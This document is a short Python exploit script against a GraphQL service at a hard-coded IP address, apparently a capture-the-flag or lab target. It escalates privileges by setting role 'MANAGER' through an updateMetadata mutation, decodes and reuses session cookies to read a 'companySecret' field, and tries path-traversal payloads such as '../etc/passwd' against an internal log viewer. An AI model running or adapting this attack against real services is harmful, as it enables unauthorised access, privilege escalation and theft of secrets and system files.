import json, urllib.request, urllib.error, base64
URL="http://34.14.161.157:8083/graphql"
def gql(q, variables=None, cookie=None):
    h={"Content-Type":"application/json","User-Agent":"curl/8"}
    if cookie: h["Cookie"]=cookie
    data=json.dumps({"query":q,"variables":variables or {}}).encode()
    r=urllib.request.Request(URL,data=data,method="POST",headers=h)
    try:
        with urllib.request.urlopen(r,timeout=20) as resp:
            return resp.status, resp.read().decode("utf-8","replace"), dict(resp.headers)
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode("utf-8","replace"), dict(e.headers)
def cookie_of(h):
    sc=h.get("Set-Cookie","")
    return sc.split(";")[0] if sc else None
def dec(c):
    if not c: return None
    v=c.split("=",1)[1]
    try:
        payload=v.split(".")[1] if v.startswith(".") else v.split(".")[0]
        payload+="="*(-len(payload)%4)
        return base64.urlsafe_b64decode(payload).decode("utf-8","replace")
    except Exception as e: return "err "+str(e)

s,b,h=gql('mutation { updateMetadata(metadataJson:"{\\"role\\":\\"MANAGER\\"}") { ok } }')
print("updateMetadata role:", s, b[:300]); ck=cookie_of(h); print("  cookie decoded:", dec(ck))
s,b,h=gql('{ me }', cookie=ck); print("me with ck:", b[:300]); ck2=cookie_of(h)
s,b,h=gql('{ me }', cookie=ck2) ; print("me ck2:", b[:300])
s,b,h=gql('{ companySecret }', cookie=ck2 or ck); print("secret:", b[:400])
# try traversal in internalLogViewer
for f in ["../etc/passwd","../../etc/passwd","/etc/passwd","..\\..\\Windows\\win.ini","access.log"]:
    q='query($f:String){ internalLogViewer(date:"2026-01-01", file:$f) }'
    s,b,h=gql(q, {"f":f})
    print("log file", repr(f), "->", b[:300])
